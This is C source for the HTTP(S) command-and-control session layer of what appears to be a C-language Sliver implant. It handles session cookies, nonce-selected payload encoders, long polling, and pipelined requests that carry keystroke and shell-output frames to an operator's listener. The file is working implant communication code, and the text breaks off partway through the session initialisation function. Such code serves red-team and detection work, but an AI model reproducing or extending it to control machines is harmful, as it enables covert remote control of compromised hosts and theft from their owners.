/* src/transport/http_session.c - Sliver HTTP(S) C2 session layer (H3).
 *
 * The real listener does not accept bare envelopes: it authenticates a session
 * cookie, decodes the body with a nonce-selected encoder and decrypts it with the
 * session's CipherContext. This module implements that conversation; the
 * primitives come from H1/H2.
 *
 *   establish: HTTPSessionInit{Key} -> age key exchange -> POST -> 200
 *              -> remember Set-Cookie (name is random per response, see
 *                 server/c2/http.go getCookieName)
 *   send     : POST encode(cipher(envelope))      -> 202 Accepted
 *   recv     : GET  (cookie) -> 200 verify(sig) + decode(cipher(body)) | 204 idle
 *                                                                    | 403 stale
 *   close    : flush the send queue, drop both connections and the cookie
 *
 * The request nonce carries the selected codec (EncoderFromNonce: id = nonce %
 * 65537), so no in-band negotiation is needed: both sides derive it from the
 * same id in the injected configuration.
 *
 * Wire directions are NOT symmetric (see docs/refactor/23-http-c2-protocol.md §2):
 *   upstream   : bare nonce||AEAD, the server decrypts from byte 0 (no signature);
 *   downstream : [74B minisign raw signature][nonce||AEAD], verified here.
 *
 * Latency: one POST carries exactly one envelope (the server unmarshals the whole
 * plaintext into a single Envelope), so batching happens at the HTTP layer instead:
 * both directions keep their connection alive, and envelopes that arrive within
 * SLIVER_HTTP_SESSION_FLUSH_WINDOW_MS are written back to back before the
 * responses are drained (request pipelining), turning N round trips into one.
 */
#include "sliver/http_session.h"

#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/config.h"
#include "sliver/crypto.h"
#include "sliver/frame.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/proto.h"
#include "sliver/transport.h"

#define HTTP_SESSION_RECV_TIMEOUT_MS 15000
/* Send coalescing: flush when this many requests are queued, or when the oldest
 * one has waited this long. A lone keystroke frame costs at most the window, a
 * burst of shell output collapses into one write + one drain. */
#define HTTP_SESSION_FLUSH_MAX_FRAMES 8
#define HTTP_SESSION_FLUSH_WINDOW_MS 5

/* Encoder used for every request/response of a session.
 *
 * The ids are per-database, so the build embeds them (config.encoders) and
 * sliver_encoder_pick_nonce() emits a nonce congruent to the chosen codec's id.
 * That is what keeps the listener decoding with the same codec we encode with.
 *
 * SLIVER_HTTP_SESSION_ENCODER pins one codec at build time (-1 = choose at run
 * time); the offline encoder regression drives it via -DSLIVER_HTTP_ENCODER.
 * The run-time order is base64 -> hex -> base32 -> nop: the first codec this
 * build carries an id for, with NOP (the identity transform) as the last resort. */
#ifndef SLIVER_HTTP_SESSION_ENCODER
#define SLIVER_HTTP_SESSION_ENCODER -1
#endif
#define HTTP_SESSION_MAX_RESPONSE (8u * 1024u * 1024u)
#define HTTP_SESSION_MAX_PENDING (4u * 1024u * 1024u)
#define HTTP_SESSION_CONN_BUF 8192u

/* Resolves the codec for a new session (see the macro comment above). */
/* Declared before use: GCC 14 makes an implicit function declaration an error, GCC 13 only warns,
 * which is how this survived - the file is not compiled by any default build here. */
static int session_flush_locked(sliver_http_session_t *s);

static sliver_encoder_kind_t session_pick_encoder(void) {
#if SLIVER_HTTP_SESSION_ENCODER >= 0
  const sliver_encoder_kind_t pinned = (sliver_encoder_kind_t)SLIVER_HTTP_SESSION_ENCODER;
  unsigned long long nonce = 0;
  if (pinned != SLIVER_ENCODER_NOP && sliver_encoder_pick_nonce(pinned, &nonce) != 0) {
    LOG_WARN("http-c2: encoder %s has no id in this build, using nop",
             sliver_encoder_kind_name(pinned));
    return SLIVER_ENCODER_NOP;
  }
  return pinned;
#else
  static const sliver_encoder_kind_t order[] = {SLIVER_ENCODER_BASE64, SLIVER_ENCODER_HEX,
                                                SLIVER_ENCODER_BASE32};
  size_t i;
  for (i = 0; i < sizeof(order) / sizeof(order[0]); ++i) {
    unsigned long long nonce = 0;
    if (sliver_encoder_pick_nonce(order[i], &nonce) == 0) {
      return order[i];
    }
  }
  return SLIVER_ENCODER_NOP;
#endif
}

/* --- stage-tagged diagnostics -------------------------------------------- */
/* "http: session establish failed" on its own says nothing: the failure can be
 * TCP, the TLS handshake, the HTTP status, the encoder or the age layer. Every
 * failing step below records a one-line reason here and the callers print it. */
static char g_http_err[256];

static void http_err(const char *fmt, ...) {
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(g_http_err, sizeof(g_http_err), fmt, ap);
  va_end(ap);
  if (g_http_err[0] == '\0') {
    (void)snprintf(g_http_err, sizeof(g_http_err), "unknown");
  }
}

const char *sliver_http_session_last_error(void) {
  return g_http_err[0] != '\0' ? g_http_err : "ok";
}

void sliver_http_session_clear_error(void) {
  g_http_err[0] = '\0';
}

/* --- one keep-alive connection ------------------------------------------- */
typedef struct {
  sliver_socket_t *sock;
  sliver_tls_t *tls;
  /* Read-ahead buffer: with keep-alive one read can span several responses, so
   * leftovers belong to this connection, not to the caller. */
  unsigned char buf[HTTP_SESSION_CONN_BUF];
  size_t have;
  size_t off;
  int poll; /* 1 = the long-poll connection (its timeout is the poll timeout) */
  /* Connection-level deadline (0 = none). A TLS read returns -2 every 100 ms so
   * writers can interleave, and a plain socket returns -2 on its own receive
   * timeout; both mean "nothing yet", so reads and writes retry -2 until this
   * instant and only then report a timeout. */
  long long deadline_ms;
  /* This connection's response timeout (post vs poll differ); s->timeout_ms is
   * shared by both and gets overwritten by whichever was opened last. */
  int timeout_ms;
} session_conn_t;

static void conn_destroy(session_conn_t *c) {
  if (c == NULL) {
    return;
  }
  if (c->tls != NULL) {
    sliver_tls_close(c->tls);
  }
  if (c->sock != NULL) {
    sliver_socket_close(c->sock);
  }
  c->tls = NULL;
  c->sock = NULL;
  c->have = 0;
  c->off = 0;
}

static void conn_release(void **slot) {
  session_conn_t *c = (session_conn_t *)*slot;
  if (c == NULL) {
    return;
  }
  conn_destroy(c);
  free(c);
  *slot = NULL;
}

static void conn_deadline_set(session_conn_t *c, int timeout_ms) {
  c->deadline_ms = timeout_ms > 0 ? (long long)sliver_now_ms() + (long long)timeout_ms : 0;
}

static int conn_deadline_expired(const session_conn_t *c) {
  return c->deadline_ms != 0 && (long long)sliver_now_ms() >= c->deadline_ms;
}

static int conn_open(sliver_http_session_t *s, int poll, void **slot) {
  session_conn_t *c;
  int timeout_ms = HTTP_SESSION_RECV_TIMEOUT_MS;

  if (*slot != NULL) {
    return 0;
  }
  c = (session_conn_t *)calloc(1, sizeof(*c));
  if (c == NULL) {
    return -1;
  }
  c->poll = poll;
  if (poll && s->poll_timeout_ns > 0) {
    long long ms = s->poll_timeout_ns / 1000000LL;
    if (ms > 0 && ms < 120000) {
      timeout_ms = (int)ms;
    }
  }
  s->timeout_ms = timeout_ms;
  c->timeout_ms = timeout_ms;
  if (s->use_tls) {
    char errbuf[256];
    errbuf[0] = '\0';
    if (sliver_tls_connect_plain(&c->tls, s->host, s->port, errbuf, sizeof(errbuf)) != 0) {
      http_err("tls: handshake to %s:%u failed (%s)", s->host, (unsigned)s->port, errbuf);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(c);
      return -1;
    }
  } else {
    c->sock = sliver_tcp_connect(s->host, s->port);
    if (c->sock == NULL) {
      http_err("tcp: connect to %s:%u failed", s->host, (unsigned)s->port);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(c);
      return -1;
    }
    sliver_socket_set_recv_timeout(c->sock, timeout_ms);
    sliver_socket_set_send_timeout(c->sock, HTTP_SESSION_RECV_TIMEOUT_MS);
  }
  *slot = c;
  return 0;
}

static long conn_raw_read(session_conn_t *c, void *dst, size_t len) {
  long n;
  if (c->tls != NULL) {
    n = sliver_tls_read(c->tls, dst, len);
  } else {
    n = sliver_socket_recv(c->sock, dst, len);
  }
  if (n <= 0) {
    LOG_DEBUG("http-c2: read -> %ld (tls=%d)", n, c->tls != NULL);
  }
  return n;
}

static int conn_write_all(session_conn_t *c, const void *buf, size_t len) {
  const unsigned char *p = (const unsigned char *)buf;
  size_t sent = 0;
  while (sent < len) {
    long n = c->tls != NULL ? sliver_tls_write(c->tls, p + sent, len - sent)
                            : sliver_socket_send(c->sock, p + sent, len - sent);
    if (n == -2) {
      /* Send buffer full / peer not reading yet: retryable, unlike a hard error. */
      if (conn_deadline_expired(c)) {
        http_err("request: write timed out after %u/%u bytes", (unsigned)sent,
                 (unsigned)len);
        LOG_WARN("http-c2: %s", sliver_http_session_last_error());
        return -2;
      }
      sliver_sleep_ms(5);
      continue;
    }
    if (n <= 0) {
      /* "sent nothing" and "sent half a request" look identical to the peer: it
       * just sits there waiting for the rest. Log the numbers instead. */
      http_err("request: write failed after %u/%u bytes (tls=%d, rc=%ld)", (unsigned)sent,
               (unsigned)len, c->tls != NULL, n);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      return -1;
    }
    sent += (size_t)n;
  }
  LOG_DEBUG("http-c2: wrote %u bytes (tls=%d)", (unsigned)len, c->tls != NULL);
  return 0;
}/* Pulls more bytes into the connection buffer (compacting the leftovers first). */
static int conn_fill(session_conn_t *c) {
  long n;
  if (c->off > 0) {
    if (c->have > c->off) {
      memmove(c->buf, c->buf + c->off, c->have - c->off);
    }
    c->have -= c->off;
    c->off = 0;
  }
  if (c->have >= sizeof(c->buf)) {
    return -1; /* headers longer than the read-ahead buffer */
  }
  n = conn_raw_read(c, c->buf + c->have, sizeof(c->buf) - c->have);
  if (n == -2) {
    return -2; /* nothing available yet: the caller decides whether to wait */
  }
  if (n <= 0) {
    return -1; /* clean EOF or a hard error */
  }
  c->have += (size_t)n;
  return 0;
}static int conn_read_exact(session_conn_t *c, unsigned char *dst, size_t len) {
  size_t got = 0;
  while (got < len) {
    size_t avail = c->have - c->off;
    if (avail == 0) {
      int frc = conn_fill(c);
      if (frc == -2) {
        if (conn_deadline_expired(c)) {
          return -2;
        }
        sliver_sleep_ms(5);
        continue;
      }
      if (frc != 0) {
        return -1;
      }
      avail = c->have - c->off;
    }
    {
      size_t take = avail < (len - got) ? avail : (len - got);
      memcpy(dst + got, c->buf + c->off, take);
      c->off += take;
      got += take;
    }
  }
  return 0;
}static int conn_read_line(session_conn_t *c, char *line, size_t cap) {
  size_t used = 0;
  for (;;) {
    size_t avail = c->have - c->off;
    if (avail == 0) {
      int frc = conn_fill(c);
      if (frc == -2) {
        if (conn_deadline_expired(c)) {
          return -2;
        }
        sliver_sleep_ms(5);
        continue;
      }
      if (frc != 0) {
        return -1;
      }
      continue;
    }
    {
      unsigned char ch = c->buf[c->off++];
      if (ch == '\n') {
        if (used > 0 && line[used - 1] == '\r') {
          used--;
        }
        line[used] = '\0';
        return 0;
      }
      if (used + 1 >= cap) {
        return -1;
      }
      line[used++] = (char)ch;
    }
  }
}static int conn_read_to_eof(session_conn_t *c, unsigned char **body, size_t *body_len) {
  size_t cap = 4096;
  size_t len = 0;
  unsigned char *buf = (unsigned char *)malloc(cap);
  if (buf == NULL) {
    return -1;
  }
  for (;;) {
    size_t avail = c->have - c->off;
    if (avail == 0) {
      if (conn_fill(c) != 0) {
        break;
      }
      avail = c->have - c->off;
    }
    if (len + avail > HTTP_SESSION_MAX_RESPONSE) {
      free(buf);
      return -1;
    }
    if (len + avail > cap) {
      size_t want = cap;
      unsigned char *grown;
      while (want < len + avail) {
        want *= 2;
      }
      grown = (unsigned char *)realloc(buf, want);
      if (grown == NULL) {
        free(buf);
        return -1;
      }
      buf = grown;
      cap = want;
    }
    memcpy(buf + len, c->buf + c->off, avail);
    len += avail;
    c->off += avail;
  }
  *body = buf;
  *body_len = len;
  return 0;
}

/* Case-insensitive "does this header block contain `name` as a field"? */
static const char *header_find(const char *hdrs, size_t len, const char *name) {
  size_t name_len = strlen(name);
  size_t i;
  for (i = 0; i + name_len < len; ++i) {
    size_t j;
    if (i != 0 && hdrs[i - 1] != '\n') {
      continue;
    }
    for (j = 0; j < name_len; ++j) {
      char a = hdrs[i + j];
      if (a >= 'A' && a <= 'Z') {
        a = (char)(a - 'A' + 'a');
      }
      if (a != name[j]) {
        break;
      }
    }
    if (j == name_len && hdrs[i + name_len] == ':') {
      return hdrs + i + name_len + 1;
    }
  }
  return NULL;
}

static int header_contains(const char *hdrs, size_t len, const char *name,
                           const char *needle) {
  const char *v = header_find(hdrs, len, name);
  size_t limit;
  size_t needle_len = strlen(needle);
  size_t i;
  if (v == NULL) {
    return 0;
  }
  limit = (size_t)(hdrs + len - v);
  for (i = 0; i + needle_len <= limit; ++i) {
    size_t j;
    for (j = 0; j < needle_len; ++j) {
      char a = v[i + j];
      if (a >= 'A' && a <= 'Z') {
        a = (char)(a - 'A' + 'a');
      }
      if (a != needle[j]) {
        break;
      }
    }
    if (j == needle_len) {
      return 1;
    }
  }
  return 0;
}

static int header_number(const char *hdrs, size_t len, const char *name,
                         unsigned long long *out) {
  const char *v = header_find(hdrs, len, name);
  unsigned long long n = 0;
  int digits = 0;
  if (v == NULL) {
    return -1;
  }
  while (*v == ' ' || *v == '\t') {
    v++;
  }
  while (*v >= '0' && *v <= '9') {
    n = n * 10 + (unsigned long long)(*v - '0');
    v++;
    digits++;
  }
  if (digits == 0) {
    return -1;
  }
  *out = n;
  return 0;
}

/* Reads one response. *keep_alive is cleared when the connection cannot be
 * reused (server said close, or the body was delimited by EOF). The session is
 * updated with any rotated Set-Cookie, which is why it is passed in. */
static void session_absorb_cookie(sliver_http_session_t *s, const char *hdr_block,
                                  size_t len);

/* Reads until the end of the header block; returns its length, or -1 on EOF. */
static int conn_read_headers(session_conn_t *c, size_t *hdr_len_out) {
  size_t hdr_len = 0;
  size_t scan;

  if (c == NULL || hdr_len_out == NULL) {
    return -1;
  }
  for (;;) {
    size_t avail = c->have - c->off;
    int found = 0;
    for (scan = 0; scan + 3 < avail; ++scan) {
      const unsigned char *p = c->buf + c->off + scan;
      if (p[0] == '\r' && p[1] == '\n' && p[2] == '\r' && p[3] == '\n') {
        hdr_len = scan + 4;
        found = 1;
        break;
      }
    }
    if (found) {
      break;
    }
    {
      int frc = conn_fill(c);
      if (frc == -2) {
        if (conn_deadline_expired(c)) {
          return -2; /* nothing in time: an idle poll, not a dead link */
        }
        sliver_sleep_ms(5);
        continue;
      }
      if (frc != 0) {
        /* conn_fill() returns -1 when the read-ahead buffer is full, which is how the
         * implicit header limit (HTTP_SESSION_CONN_BUF, 8 KiB) is enforced. Say so: a bare
         * "EOF" made an over-long header look like a dropped connection. */
        if (c->have >= HTTP_SESSION_CONN_BUF) {
          LOG_WARN("http-c2: response headers exceed %u bytes (%u buffered), refusing",
                   (unsigned)HTTP_SESSION_CONN_BUF, (unsigned)c->have);
        }
        return -1; /* EOF (or an over-long header block) before the headers arrived */
      }
    }
  }
  *hdr_len_out = hdr_len;
  return 0;
}/* transfer-encoding: chunked. The body length is only known once the terminating
 * zero chunk arrives, so the buffer grows on demand. */
static int conn_read_chunked_body(session_conn_t *c, unsigned char **body, size_t *body_len) {
  unsigned char *buf = NULL;
  size_t cap = 0;
  size_t len = 0;

  for (;;) {
    char line[64];
    unsigned long long chunk = 0;
    size_t i;
    if (conn_read_line(c, line, sizeof(line)) != 0) {
      free(buf);
      return -1;
    }
    for (i = 0; line[i] != '\0'; ++i) {
      int v;
      char ch = line[i];
      if (ch >= '0' && ch <= '9') {
        v = ch - '0';
      } else if (ch >= 'a' && ch <= 'f') {
        v = ch - 'a' + 10;
      } else if (ch >= 'A' && ch <= 'F') {
        v = ch - 'A' + 10;
      } else {
        break;
      }
      chunk = chunk * 16 + (unsigned long long)v;
    }
    if (chunk == 0) {
      (void)conn_read_line(c, line, sizeof(line)); /* trailing CRLF */
      break;
    }
    if (len + (size_t)chunk > HTTP_SESSION_MAX_RESPONSE) {
      free(buf);
      return -1;
    }
    if (len + (size_t)chunk > cap) {
      size_t want = cap == 0 ? 4096 : cap;
      unsigned char *grown;
      /* Additive bound: a bogus chunk length used to wrap `len + chunk`, skip the
       * realloc (cap stays 0) and then memcpy into a NULL buffer. */
      if ((size_t)chunk > HTTP_SESSION_MAX_RESPONSE ||
          len > HTTP_SESSION_MAX_RESPONSE - (size_t)chunk) {
        free(buf);
        return -1;
      }
      while (want < len + (size_t)chunk) {
        if (want > (SIZE_MAX / 2)) {
          want = len + (size_t)chunk;
          break;
        }
        want *= 2;
      }
      grown = (unsigned char *)realloc(buf, want);
      if (grown == NULL) {
        free(buf);
        return -1;
      }
      buf = grown;
      cap = want;
    }
    if (conn_read_exact(c, buf + len, (size_t)chunk) != 0) {
      free(buf);
      return -1;
    }
    len += (size_t)chunk;
    (void)conn_read_line(c, line, sizeof(line)); /* CRLF after the chunk */
  }
  if (body != NULL) {
    *body = buf;
    *body_len = len;
  } else {
    free(buf);
  }
  return 0;
}

/* content-length framed body (0 bytes returns immediately). */
static int conn_read_length_body(session_conn_t *c, unsigned long long clen,
                                 unsigned char **body, size_t *body_len) {
  unsigned char *buf;

  if (clen > HTTP_SESSION_MAX_RESPONSE) {
    return -1;
  }
  if (clen == 0) {
    return 0;
  }
  buf = (unsigned char *)malloc((size_t)clen);
  if (buf == NULL) {
    return -1;
  }
  if (conn_read_exact(c, buf, (size_t)clen) != 0) {
    free(buf);
    return -1;
  }
  if (body != NULL) {
    *body = buf;
    *body_len = (size_t)clen;
  } else {
    free(buf);
  }
  return 0;
}

/* No framing headers: the body runs to EOF, so the connection is spent. */
static int conn_read_eof_body(session_conn_t *c, unsigned char **body, size_t *body_len) {
  unsigned char *buf = NULL;
  size_t len = 0;

  if (conn_read_to_eof(c, &buf, &len) != 0) {
    return -1;
  }
  if (body != NULL) {
    *body = buf;
    *body_len = len;
  } else {
    free(buf);
  }
  return 0;
}

static int conn_read_response(sliver_http_session_t *s, session_conn_t *c, int *status,
                              unsigned char **body, size_t *body_len, int *keep_alive) {
  size_t hdr_len = 0;
  const char *status_line;
  size_t hdr_block;
  unsigned long long clen = 0;
  int has_len;
  int chunked;
  int wants_close;
  int no_body;

  if (body != NULL) {
    *body = NULL;
  }
  if (body_len != NULL) {
    *body_len = 0;
  }
  *keep_alive = 1;

  /* One deadline per response: a TLS tick or a socket timeout inside it is a
   * retryable "nothing yet", not a dead connection. */
  conn_deadline_set(c, c->timeout_ms != 0 ? c->timeout_ms : s->timeout_ms);
  {
    int hrc = conn_read_headers(c, &hdr_len);
    if (hrc == -2) {
      return 1; /* idle: the caller keeps the connection */
    }
    if (hrc != 0) {
      return -1;
    }
  }
  status_line = (const char *)(c->buf + c->off);
  if (hdr_len < 12 || memcmp(status_line, "HTTP/1.", 7) != 0) {
    return -1;
  }
  /* "HTTP/1.1 abc" used to produce a garbage status that fell through every branch
   * and silently dropped the response. */
  if (status_line[8] != ' ' || status_line[9] < '0' || status_line[9] > '9' ||
      status_line[10] < '0' || status_line[10] > '9' || status_line[11] < '0' ||
      status_line[11] > '9') {
    return -1;
  }
  *status = (status_line[9] - '0') * 100 + (status_line[10] - '0') * 10 +
            (status_line[11] - '0');

  hdr_block = hdr_len;
  has_len = header_number(status_line, hdr_block, "content-length", &clen) == 0;
  chunked = header_contains(status_line, hdr_block, "transfer-encoding", "chunked");
  wants_close = header_contains(status_line, hdr_block, "connection", "close");
  no_body = (*status == 204 || *status == 304 || (*status >= 100 && *status < 200));

  /* The listener rotates the cookie NAME on every response (getCookieName); the value
   * identifies the session, so remember whatever arrived last. Pass the real header
   * block: the old 1 KiB copy silently hid any cookie that came later in the headers. */
  session_absorb_cookie(s, status_line, hdr_block);
  if (wants_close) {
    *keep_alive = 0;
  }
  c->off += hdr_len;

  if (no_body) {
    return 0;
  }
  if (chunked) {
    return conn_read_chunked_body(c, body, body_len);
  }
  if (has_len) {
    return conn_read_length_body(c, clen, body, body_len);
  }
  *keep_alive = 0;
  return conn_read_eof_body(c, body, body_len);
}

/* --- request building ---------------------------------------------------- */
/* The listener derives the encoder from a nonce carried in the URL
 * (server/c2/http.go getNoncesFromURL: query values or path segments that parse
 * as uint64). Without one it answers 404 with ErrMissingNonce. We emit a nonce
 * congruent to the session's codec id (sliver_encoder_pick_nonce), which is 0 for
 * NOP so the server selects NoEncoder, and use a one-character query key because
 * the authenticated lookup matches keys whose length equals
 * ImplantConfig.NonceQueryLength (1 in the default profile). */
static void session_target(sliver_http_session_t *s, char *out, size_t cap) {
  sliver_http_c2_t prof;
  const char *chars = "abcdefghijklmnopqrstuvwxyz";
  char key = 'a';
  unsigned long long nonce = 0;
  memset(&prof, 0, sizeof(prof));
  if (sliver_config_http_c2(&prof) == 1 && prof.nonce_query_arg_chars != NULL &&
      prof.nonce_query_arg_chars[0] != '\0') {
    chars = prof.nonce_query_arg_chars;
  }
  if (sliver_encoder_pick_nonce(s->enc, &nonce) == 0 && nonce != 0) {
    key = chars[nonce % strlen(chars)];
  }
  if (nonce == 0) {
    nonce = 65537ull;
  }
  (void)snprintf(out, cap, "%s%c%c=%llu", s->base_path,
                 strchr(s->base_path, '?') != NULL ? '&' : '?', key, nonce);
}

/* Builds a complete HTTP/1.1 request (head + body) so N of them can be written
 * back to back before any response is drained. */
static int request_build(sliver_http_session_t *s, const char *method, const void *body,
                         size_t body_len, int keep_alive, unsigned char **out,
                         size_t *out_len) {
  char target[768];
  char head[1024];
  int head_len;
  unsigned char *buf;

  session_target(s, target, sizeof(target));
  if (s->have_cookie) {
    head_len = snprintf(head, sizeof(head),
                        "%s %s HTTP/1.1\r\n"
                        "Host: %s:%u\r\n"
                        "Content-Type: application/octet-stream\r\n"
                        "Content-Length: %u\r\n"
                        "Cookie: %s=%s\r\n"
                        "%s"
                        "\r\n",
                        method, target, s->host, (unsigned)s->port, (unsigned)body_len,
                        s->cookie_name, s->cookie_value,
                        keep_alive ? "Connection: keep-alive\r\n" : "Connection: close\r\n");
  } else {
    head_len = snprintf(head, sizeof(head),
                        "%s %s HTTP/1.1\r\n"
                        "Host: %s:%u\r\n"
                        "Content-Type: application/octet-stream\r\n"
                        "Content-Length: %u\r\n"
                        "%s"
                        "\r\n",
                        method, target, s->host, (unsigned)s->port, (unsigned)body_len,
                        keep_alive ? "Connection: keep-alive\r\n" : "Connection: close\r\n");
  }
  if (head_len <= 0 || (size_t)head_len >= sizeof(head)) {
    return -1;
  }
  buf = (unsigned char *)malloc((size_t)head_len + body_len);
  if (buf == NULL) {
    return -1;
  }
  memcpy(buf, head, (size_t)head_len);
  if (body_len != 0 && body != NULL) {
    memcpy(buf + head_len, body, body_len);
  }
  *out = buf;
  *out_len = (size_t)head_len + body_len;
  return 0;
}

/* Case-insensitive, length-bounded header search: the old code used strstr on a 1 KiB
 * copy of the header block, so a cookie that arrived after the first kilobyte (or with a
 * differently cased header name) was silently missed and the session 403'd later. */
static const char *find_header_ci(const char *hdr, size_t len, const char *needle,
                                  size_t needle_len) {
  size_t i;

  if (hdr == NULL || needle == NULL || len < needle_len) {
    return NULL;
  }
  for (i = 0; i + needle_len <= len; ++i) {
    size_t k = 0;
    while (k < needle_len) {
      char a = hdr[i + k];
      char b = needle[k];
      if (a >= 'A' && a <= 'Z') {
        a = (char)(a - 'A' + 'a');
      }
      if (b >= 'A' && b <= 'Z') {
        b = (char)(b - 'A' + 'a');
      }
      if (a != b) {
        break;
      }
      k++;
    }
    if (k == needle_len) {
      return hdr + i;
    }
  }
  return NULL;
}

static void session_absorb_cookie(sliver_http_session_t *s, const char *hdr, size_t len) {
  static const char k_name[] = "set-cookie:";
  const char *cookie;
  const char *hdr_end;

  if (s == NULL || hdr == NULL || len == 0) {
    return;
  }
  hdr_end = hdr + len;
  cookie = find_header_ci(hdr, len, k_name, sizeof(k_name) - 1);
  if (cookie == NULL) {
    return;
  }
  cookie += sizeof(k_name) - 1;
  while (cookie < hdr_end && *cookie == ' ') {
    cookie++;
  }
  {
    const char *eq = memchr(cookie, '=', (size_t)(hdr_end - cookie));
    if (eq != NULL) {
      size_t name_len = (size_t)(eq - cookie);
      const char *semi = memchr(eq + 1, ';', (size_t)(hdr_end - (eq + 1)));
      const char *stop = semi != NULL ? semi : hdr_end;
      size_t value_len;
      /* A header also ends at CRLF when no ';' follows (the last header line). */
      if (semi == NULL) {
        const char *crlf = memchr(eq + 1, '\r', (size_t)(stop - (eq + 1)));
        if (crlf != NULL) {
          stop = crlf;
        }
      }
      value_len = (size_t)(stop - (eq + 1));
      if (name_len < sizeof(s->cookie_name) && value_len < sizeof(s->cookie_value)) {
        memcpy(s->cookie_name, cookie, name_len);
        s->cookie_name[name_len] = '\0';
        memcpy(s->cookie_value, eq + 1, value_len);
        s->cookie_value[value_len] = '\0';
        s->have_cookie = 1;
        LOG_DEBUG("http-c2: session cookie %s (%u bytes)", s->cookie_name,
                  (unsigned)value_len);
      }
    }
  }
}

/* One request/response on its own throwaway connection (used for the anonymous
 * session init, where there is no cookie and therefore nothing to reuse). */
int sliver_http_session_exchange(sliver_http_session_t *s, const char *method,
                                 const char *path, const void *body, size_t body_len,
                                 int *status_out, unsigned char **resp_body,
                                 size_t *resp_len) {
  session_conn_t *conn = NULL;
  unsigned char *request = NULL;
  size_t request_len = 0;
  unsigned char *resp = NULL;
  size_t resp_size = 0;
  int keep_alive = 0;
  int status = 0;
  int rc = -1;

  if (status_out != NULL) {
    *status_out = 0;
  }
  if (resp_body != NULL) {
    *resp_body = NULL;
  }
  if (resp_len != NULL) {
    *resp_len = 0;
  }
  (void)path; /* request_build derives the target from the session/profile */

  if (conn_open(s, 0, (void **)&conn) != 0) {
    return -1;
  }
  if (request_build(s, method != NULL ? method : "GET", body, body_len, 0, &request,
                    &request_len) != 0) {
    goto done;
  }
  if (conn_write_all(conn, request, request_len) != 0) {
    goto done;
  }
  if (conn_read_response(s, conn, &status, &resp, &resp_size, &keep_alive) != 0) {
    /* No response at all (long-poll timeout): status 0 lets the caller treat it
     * as idle instead of a failure. */
    if (status_out != NULL) {
      *status_out = 0;
    }
    goto done;
  }
  if (status_out != NULL) {
    *status_out = status;
  }
  rc = 0;
  if (resp_body != NULL) {
    *resp_body = resp;
    resp = NULL;
    if (resp_len != NULL) {
      *resp_len = resp_size;
    }
  }
done:
  free(resp);
  free(request);
  conn_release((void **)&conn);
  return rc;
}

/* --- pooled request path ------------------------------------------------- */
/* Byte length of one complete request inside a batch (head + body), or 0. */
static size_t session_request_size(const unsigned char *p, size_t avail) {
  size_t i;
  for (i = 0; i + 3 < avail; ++i) {
    if (p[i] == '\r' && p[i + 1] == '\n' && p[i + 2] == '\r' && p[i + 3] == '\n') {
      size_t head_len = i + 4;
      unsigned long long body_len = 0;
      if (header_number((const char *)p, head_len, "content-length", &body_len) != 0) {
        body_len = 0;
      }
      return head_len + (size_t)body_len;
    }
  }
  return 0;
}

static void pending_clear(sliver_http_session_t *s) {
  s->pending_len = 0;
  s->pending_count = 0;
  s->pending_since_ms = 0;
}

/* Writes every queued request in one burst, then drains their responses. */
/* Lazily created; NULL when the platform cannot create it (then we run unlocked,
 * exactly like before, instead of failing the session). */
static sliver_mutex_t *flush_mutex(sliver_http_session_t *s) {
  if (s == NULL) {
    return NULL;
  }
  if (s->flush_lock == NULL) {
    s->flush_lock = sliver_mutex_create();
  }
  return (sliver_mutex_t *)s->flush_lock;
}

static int session_flush(sliver_http_session_t *s) {
  sliver_mutex_t *m;
  int rc;

  if (s == NULL) {
    return -1;
  }
  m = flush_mutex(s);
  if (m != NULL) {
    sliver_mutex_lock(m);
  }
  rc = session_flush_locked(s);
  if (m != NULL) {
    sliver_mutex_unlock(m);
  }
  return rc;
}
static int session_flush_locked(sliver_http_session_t *s) {
  size_t offset = 0;
  size_t i;
  int bad = 0;

  if (s->pending_count == 0) {
    return 0;
  }
  if (!s->established) {
    pending_clear(s);
    return -1;
  }
  if (conn_open(s, 0, &s->post_conn) != 0) {
    pending_clear(s);
    return -1;
  }
  /* One write for the whole batch: the requests are already complete HTTP
   * messages, so this is the pipelined burst. */
  if (conn_write_all((session_conn_t *)s->post_conn, s->pending, s->pending_len) != 0) {
    LOG_WARN("http-c2: batch write failed (%u frames)",
             (unsigned)s->pending_count);
    conn_release(&s->post_conn);
    pending_clear(s);
    return -1;
  }
  for (i = 0; i < s->pending_count; ++i) {
    int status = 0;
    int keep_alive = 1;
    int rc;
    size_t used = session_request_size(s->pending + offset, s->pending_len - offset);
    if (used == 0) {
      bad = 1;
      break;
    }
    offset += used; /* the request bytes are already on the wire */
    rc = conn_read_response(s, (session_conn_t *)s->post_conn, &status, NULL, NULL,
                            &keep_alive);
    if (rc != 0) {
      LOG_WARN("http-c2: post response read failed (rc=%d, %s)", rc,
               sliver_http_session_last_error());
      bad = 1;
      break;
    }
    if (status != 202 && status != 204 && status != 200) {
      LOG_WARN("http-c2: send rejected (status %d)", status);
      bad = 1;
    }
    if (!keep_alive) {
      /* The peer closed after this reply: the remaining frames of the batch have no
       * connection left. Stop reading here (a second conn_read_response would deref
       * NULL) and keep them queued for the next flush. */
      conn_release(&s->post_conn);
      break;
    }
  }
  LOG_DEBUG("http-c2: flushed %u frames (%u bytes)", (unsigned)s->pending_count,
            (unsigned)s->pending_len);
  pending_clear(s);
  if (bad) {
    /* The batch did not go through (response timed out, or the listener rejected a
     * frame). That is a transient transport hiccup, not a dead session: drop the
     * batch and keep the poll alive, which is what the Go implant does. Tearing the
     * session down here produced the field "connection closed" bursts. */
    conn_release(&s->post_conn);
    return 1;
  }
  return 0;
}

int sliver_http_session_flush(sliver_http_session_t *s) {
  if (s == NULL) {
    return -1;
  }
  return session_flush(s);
}

/* --- session protocol ---------------------------------------------------- */
int sliver_http_session_init(sliver_http_session_t *s, const char *host, uint16_t port,
                             int use_tls, const char *base_path) {
  if (s == NULL || host == NULL) {
    return -1;
  }
  memset(s, 0, sizeof(*s));
  (void)snprintf(s->host, sizeof(s->host), "%s", host);
  s->port = port;
  s->use_tls = use_tls;
  (void)snprintf(s->base_path, sizeof(s->base_path), "%s",
                 base_path != NULL && base_path[0] != '\0' ? base_path : "/");
  s->enc = session_pick_encoder();
